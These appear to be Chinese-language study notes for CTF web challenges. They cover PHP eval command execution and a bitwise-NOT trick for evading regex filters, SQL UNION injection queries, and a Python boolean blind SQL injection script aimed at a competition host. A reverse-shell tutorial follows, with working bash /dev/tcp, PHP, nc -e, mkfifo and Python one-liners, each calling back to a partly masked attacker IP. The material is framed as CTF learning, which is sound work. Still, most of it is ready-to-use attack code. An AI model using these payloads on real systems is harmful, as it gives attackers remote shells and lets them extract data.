### 知识篇

#### PHP

##### 如何执行系统命令

在RCE和文件上传等类型的题目中，往往会遇到`eval()`函数执行命令的攻击点，如以下例子：

```php
eval(system("ls /"));	/ 直接执行system函数，打印输出，eval不会执行任何内容，可以删去
eval('system("ls /");'); / system函数被放在字符串里，eval函数执行字符串（里面的PHP代码），所以需要添加;
```

第二种往往通过参数传递的方法执行：

```php
eval($_GET["cmd"]);	/ 利用方法为在url后加?cmd=system("xxx命令");
```

##### pre_match绕过技术

使用取反可以绕过字符匹配并执行命令：

```php
<?php
echo urlencode(~'system');
echo "\n";
echo urlencode(~'ls /');
echo "\n";
echo urlencode(~';');
?>
```

但是在我本地PHP8的环境下这个方法可以绕过匹配但已经不能被`eval()`执行了。

#### SQL注入

##### 使用Union查询获取信息的顺序

首先确定表的行数，联合查询只有在行数正确的时候才能返回查询结果。再确定当前数据库名，使用database()函数可以获取，或查询语句1，确定数据库名后，可以使用查询语句2列举出库中的所有表，再使用查询语句3列举出表中的所有列。

```sql
1:union select group_concat(schema_name) from information_schema.schemata
2:union select group_concat(table_name) from information_schema.tables where table_schema="ctf"
3:union select group_concat(column_name) from information_schema.columns where table_schema="ctf" and table_name="warmup"
```

##### 使用Bool Injection的自动化方法

由于布尔注入只能一个字符一个字符猜测，因此建议使用自动化脚本进行遍历比较方便。

```python
def sql_bool_injection():
    url="http://web1.0ops.sjtu.cn:40003/bool/index.php"
    params={
        "user":"1",
        "pass":""
    }

    attack_str1="1' or "
    attack_str2=" and '1'='1"
    attack_length="length((select whatsup from bool LIMIT 1))="
    for i in range(100):
       params["pass"]=attack_str1+attack_length+f"{i}"+attack_str2 
       print(params)
       r=requests.get(url,params=params)
       if len(r.text)==0:
           print(i)
           break
    
    attack_ascii="ascii(substr((select whatsup from bool LIMIT 1),1,1))=1"
    flag=""
    for j in range(1,i+1):
        for k in range(256):
           params["pass"]=attack_str1+f"ascii(substr((select whatsup from bool LIMIT 1),{j},1))={k}"+attack_str2 
           print(params)
           r=requests.get(url,params=params)
           if len(r.text)==0:
               flag+=chr(k)
               break
    print(flag)
```

### 工具篇

#### curl 请求Web服务器的命令行工具

curl是一个发起HTTP请求的工具，常用的命令有：

- -i：显示返回的HTTP请求
- -X：指定HTTP请求模式（GET/POST等）
- -d：POST数据
- -F：文件上传
- -H：指定HTTP头
- --cookie：指定HTTP请求的cookie
- -I：只显示HTTP头，不显示文件内容

### 教程篇

#### 如何反弹shell

##### 1.为什么需要反弹shell

在我们通过正向连接（即用自己的机器去连接受攻击机的IP和端口号）无法执行我们期望的命令，通常是被部署的程序或防火墙过滤，或者程序只能发送请求而无法接收请求，这时候就可以考虑反向连接，即我们指定服务端，受攻击机主动连接我们的攻击程序。通过这种方法传递一个shell给我们指定的服务器，就可以达到攻击的目的。

##### 2.反弹shell需要的资源

反弹shell往往需要一个公网IP的服务器（可以在阿里云、腾讯云等购买），并开放指定端口的IPv4连接，如在端口号1234中进行攻击，可以在安全组策略中开放端口号1234的所有协议，并设置来源为0.0.0.0，即任意IP。反弹shell需要的工具根据不同的攻击方法，可能需要用到nc、php、python等，这些基础工具在很多服务器上都预先安装好了。

##### 3.开启监听

使用nc在攻击端口开启监听：

```shell
nc -lvvp 2333
nc -lvvn 2333
```

##### 4.反向连接

使用bash：

```shell
bash -c "bash -i >& /dev/tcp/47.xxx.xxx.72/2333 0>&1"
```

使用PHP：

```shell
php -r '
$sock = stream_socket_client("tcp://123.xx.xx.91:2333");
$proc = proc_open("/bin/sh", [
    0 => $sock,
    1 => $sock,
    2 => $sock,
], $pipes);
proc_close($proc);
'
```

使用nc：

如果nc使用的是未阉割版的（服务器预装的很可能没有-e选项），那么可以直接

```shell
nc -e /bin/sh 192.xx.xx.129 2333或
nc 192.xx.xx.129 2333 -e /bin/sh 如果在根目录替换成sh
```

如果不使用-e可以

```shell
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.xx.xx.129 2333 >/tmp/f
```

使用python：

```shell
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("47.xxx.xxx.72",2333));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

**具体使用什么方法还需要根据题目要求来决定。**

### 赛题篇